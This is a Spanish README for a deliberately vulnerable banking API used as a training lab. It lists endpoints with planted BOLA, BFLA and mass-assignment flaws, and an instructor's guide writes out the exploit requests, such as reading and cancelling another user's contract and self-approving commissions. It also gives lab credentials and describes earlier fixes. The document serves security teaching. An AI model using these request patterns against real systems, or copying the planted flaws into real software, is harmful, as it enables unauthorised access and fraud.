# FisaBank v1.1 — Patch Día 5 🎯

Actualización del proyecto de laboratorio para el **Lab 2.1 — Día 5**.

Incluye:
- ✅ Fixes de BOLA, BFLA y Mass Assignment de v1 (ya trabajados en Días 3 y 4)
- ✅ 3 controladores nuevos con vulnerabilidades más sutiles — contexto TFSCO
- ✅ Datos seed extendidos (concesionarios, contratos, comisiones)

---

## Instrucciones de integración

```bash
# 1. Copiar los archivos al proyecto existente
cp Models/Entities_additions.cs   FisaBank/src/FisaBank.Api/Models/
cp Data/FisaBankDbContext.cs       FisaBank/src/FisaBank.Api/Data/
cp Controllers/ContractsController.cs    FisaBank/src/FisaBank.Api/Controllers/
cp Controllers/CommissionsController.cs  FisaBank/src/FisaBank.Api/Controllers/
cp Controllers/DealershipsController.cs  FisaBank/src/FisaBank.Api/Controllers/

# 2. Abrir Models/Entities.cs y agregar al final el contenido de Entities_additions.cs
#    (o reemplazar el archivo completo si se prefiere)

# 3. Eliminar la DB anterior para que el seed corra con los datos nuevos
rm FisaBank/src/FisaBank.Api/fisabank.db

# 4. Arrancar
cd FisaBank/src/FisaBank.Api && dotnet run

# Swagger: http://localhost:5000/swagger
```

---

## Credenciales (sin cambios)

| Rol     | Email                 | Password     |
|---------|-----------------------|--------------|
| Usuario | carlos@tfsco.com      | Abc123!      |
| Usuario | laura@tfsco.com       | Xyz789!      |
| Admin   | admin@fisabank.com    | Admin@2026!  |

---

## Nuevos endpoints para el Lab 2.1

### Contracts
| Método | Ruta                           | Vuln      |
|--------|--------------------------------|-----------|
| GET    | /api/contracts                 | —         |
| GET    | /api/contracts/{id}            | ❌ BOLA   |
| GET    | /api/contracts/{id}/summary    | ❌ BOLA   |
| PATCH  | /api/contracts/{id}/status     | ❌ BOLA   |

### Commissions
| Método | Ruta                           | Vuln                |
|--------|--------------------------------|---------------------|
| GET    | /api/commissions               | —                   |
| GET    | /api/commissions/{id}          | ❌ BOLA             |
| POST   | /api/commissions               | ❌ Mass Assignment  |
| PATCH  | /api/commissions/{id}/notes    | —                   |

### Dealerships
| Método | Ruta                           | Vuln                |
|--------|--------------------------------|---------------------|
| GET    | /api/dealerships               | —                   |
| GET    | /api/dealerships/{id}          | —                   |
| GET    | /api/dealerships/{id}/report   | ❌ BFLA             |
| POST   | /api/dealerships               | ❌ Mass Assignment  |

---

## Vulnerabilidades plantadas — guía del instructor

### VULN-C01 y C02 — BOLA en Contratos (más sutil que v1)
La trampa: `GET /api/contracts` **sí** filtra por OwnerId (parece correcto).
Solo `GET /api/contracts/{id}` y `PATCH /api/contracts/{id}/status` fallan.

**Exploit:**
```http
# Login como carlos → token de carlos
GET /api/contracts/2   → devuelve contrato TFS-2026-00067 de Laura 💥
# VIN, tasa de interés y cuota mensual de laura expuestos

PATCH /api/contracts/2/status
{ "status": "cancelled" }
→ Carlos cancela el contrato de Laura 💥
```

### VULN-M01, M02, M03 — Mass Assignment + BOLA en Comisiones
**Exploit Mass Assignment:**
```json
POST /api/commissions
{
  "contractId": 1,
  "dealershipId": 1,
  "amount": 99000000,
  "status": "approved",
  "approvedBy": "admin@fisabank.com",
  "notes": "Comisión autogestión"
}
→ Comisión de $99M aprobada sin flujo real 💥
```

**Exploit BOLA:**
```http
GET /api/commissions/2   → comisión de Laura ($2,900,000 aprobada) 💥
```

### VULN-D01 — BFLA en Reporte de Concesionario
```http
# Con token de carlos (usuario básico)
GET /api/dealerships/1/report
→ 200 OK con CreditLimit=$500,000,000, volumen total, tasas promedio 💥
```

### VULN-D02 — Mass Assignment en Registro de Concesionario
```json
POST /api/dealerships
{
  "name": "Concesionario Falso S.A.S.",
  "nit": "999.999.999-9",
  "city": "Bogotá",
  "region": "Cundinamarca",
  "contactEmail": "falso@evil.com",
  "contactPhone": "+57 300 000 0000",
  "creditLimit": 999000000,
  "isVerified": true,
  "category": "elite"
}
→ Concesionario auto-verificado con $999M de cupo 💥
```

---

## Qué se corrigió respecto a v1

| VULN | Fix |
|------|-----|
| BOLA — PaymentsController | `p.OwnerId == userId` en GetPaymentById, UpdatePaymentStatus y DeletePayment |
| BFLA — AdminController | `[Authorize(Roles = "Admin")]` explícito |
| Mass Assignment — RegisterRequest | Eliminado `IsAdmin` del DTO; hardcodeado `IsAdmin = false` |
| Mass Assignment — CreatePaymentRequest | Eliminados `OwnerId` y `Status`; asignados por servidor |
